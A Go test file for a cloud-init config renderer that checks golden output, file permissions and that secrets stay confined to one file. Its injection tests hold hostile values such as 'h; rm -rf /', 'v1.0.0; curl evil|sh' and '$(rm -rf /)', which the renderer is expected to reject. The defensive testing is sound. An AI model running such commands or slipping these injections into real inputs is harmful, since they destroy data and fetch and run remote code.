package cloudinit

import (
	"flag"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"gopkg.in/yaml.v3"
)

var update = flag.Bool("update", false, "rewrite golden files")

const hash = "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef"

func golden(t *testing.T, name string, p Params) string {
	t.Helper()
	got, err := Render(p)
	if err != nil {
		t.Fatal(err)
	}
	path := filepath.Join("testdata", name)
	if *update {
		if err := os.WriteFile(path, []byte(got), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	want, err := os.ReadFile(path)
	if err != nil {
		t.Fatalf("%v (run with -update to create it)", err)
	}
	if string(want) != got {
		t.Fatalf("output differs from %s (run with -update if intended):\n%s", path, got)
	}
	return got
}

func TestGoldenMinimal(t *testing.T) {
	golden(t, "minimal.golden", Params{Hostname: "bordo-1"})
}

func TestGoldenFull(t *testing.T) {
	golden(t, "full.golden", Params{
		Hostname: "bordo-1", CLIVersion: "v0.4.2", PairBootstrapHash: hash, DeepSeekKey: "sk-test-1234567890",
	})
}

func TestGoldenCustomSecretsStep(t *testing.T) {
	golden(t, "custom-secrets.golden", Params{Hostname: "bordo-1", SecretsStep: "bordo secrets init --local --quiet"})
}

func TestOutputIsValidCloudConfigWithScript(t *testing.T) {
	out, err := Render(Params{Hostname: "bordo-1", PairBootstrapHash: hash})
	if err != nil {
		t.Fatal(err)
	}
	if !strings.HasPrefix(out, "#cloud-config\n") {
		t.Fatal("missing #cloud-config header")
	}
	var doc struct {
		Hostname   string `yaml:"hostname"`
		WriteFiles []struct {
			Path, Permissions, Content string
		} `yaml:"write_files"`
	}
	if err := yaml.Unmarshal([]byte(out), &doc); err != nil {
		t.Fatalf("not valid YAML: %v", err)
	}
	if doc.Hostname != "bordo-1" || len(doc.WriteFiles) != 2 {
		t.Fatalf("unexpected document: %+v", doc)
	}
	for _, f := range doc.WriteFiles {
		if f.Permissions != "0600" && f.Permissions != "0700" {
			t.Errorf("%s has loose permissions %s", f.Path, f.Permissions)
		}
		if f.Path == "/usr/local/sbin/bordo-bootstrap.sh" {
			if !strings.HasPrefix(f.Content, "#!/bin/sh\n") || !strings.Contains(f.Content, "SECRETS STEP (replaceable)") {
				t.Errorf("script lost its shebang or secrets marker:\n%s", f.Content)
			}
		}
	}
}

func TestDeterministic(t *testing.T) {
	p := Params{Hostname: "h", CLIVersion: "1.2.3", PairBootstrapHash: hash}
	a, _ := Render(p)
	b, _ := Render(p)
	if a != b {
		t.Fatal("Render is not deterministic")
	}
}

func TestSecretsStepIsReplaceable(t *testing.T) {
	def, _ := Render(Params{Hostname: "h"})
	custom, _ := Render(Params{Hostname: "h", SecretsStep: "echo my-backend"})
	if !strings.Contains(def, "secrets init --help") || strings.Contains(def, "my-backend") {
		t.Fatal("default step wrong")
	}
	if !strings.Contains(custom, "echo my-backend") || strings.Contains(custom, "secrets init --help") {
		t.Fatal("override not applied")
	}
}

func TestRejectsShellInjection(t *testing.T) {
	bad := []Params{
		{Hostname: "h; rm -rf /"},
		{Hostname: ""},
		{Hostname: "h", CLIVersion: "v1.0.0; curl evil|sh"},
		{Hostname: "h", PairBootstrapHash: "$(id)"},
		{Hostname: "h", DeepSeekKey: "k$(id)k1234"},
		{Hostname: "h", SecretsStep: "a\x00b"},
	}
	for _, p := range bad {
		if _, err := Render(p); err == nil {
			t.Errorf("accepted %+v", p)
		}
	}
}

func TestKeyNeverEchoedInErrors(t *testing.T) {
	_, err := Render(Params{Hostname: "h", DeepSeekKey: "bad key with spaces"})
	if err == nil || strings.Contains(err.Error(), "bad key") {
		t.Fatalf("err = %v", err)
	}
}

func TestKeyOnlyInEnvFileNotScript(t *testing.T) {
	out, _ := Render(Params{Hostname: "h", DeepSeekKey: "sk-test-1234567890"})
	if strings.Count(out, "sk-test-1234567890") != 1 {
		t.Fatalf("key should appear exactly once (in the 0600 env file)")
	}
}

const tunnelToken = "tunnel-token-placeholder-0123456789abcdef"

func TestGoldenTunnel(t *testing.T) {
	out := golden(t, "tunnel.golden", Params{Hostname: "bordo-1", PairBootstrapHash: hash, TunnelToken: tunnelToken})
	var doc struct {
		WriteFiles []struct {
			Path        string `yaml:"path"`
			Permissions string `yaml:"permissions"`
			Owner       string `yaml:"owner"`
			Content     string `yaml:"content"`
		} `yaml:"write_files"`
	}
	if err := yaml.Unmarshal([]byte(out), &doc); err != nil {
		t.Fatal(err)
	}
	found := false
	for _, f := range doc.WriteFiles {
		if f.Path == "/etc/bordo/cloudflared.token" {
			found = true
			if f.Permissions != "0600" || f.Owner != "root:root" || strings.TrimSpace(f.Content) != tunnelToken {
				t.Fatalf("token file: %+v", f)
			}
		} else if strings.Contains(f.Content, tunnelToken) {
			t.Fatalf("token leaked into %s", f.Path)
		}
	}
	if !found {
		t.Fatal("no token file")
	}
	if strings.Count(out, tunnelToken) != 1 {
		t.Fatal("token must appear exactly once (the 0600 file)")
	}
	if !strings.Contains(out, "COMPOSE_PROFILES=cloudflare") {
		t.Fatal("cloudflare profile not enabled")
	}
}

func TestNoTunnelNoTokenFile(t *testing.T) {
	out, _ := Render(Params{Hostname: "bordo-1"})
	if strings.Contains(out, "cloudflared.token") || strings.Contains(out, "COMPOSE_PROFILES") {
		t.Fatal("tunnel wiring present without a token")
	}
}

func TestBadTunnelTokenIsRejectedWithoutEcho(t *testing.T) {
	bad := "short $(rm -rf /) token-with-bad-chars-0123456789"
	_, err := Render(Params{Hostname: "bordo-1", TunnelToken: bad})
	if err == nil || strings.Contains(err.Error(), "rm -rf") {
		t.Fatalf("err = %v", err)
	}
}
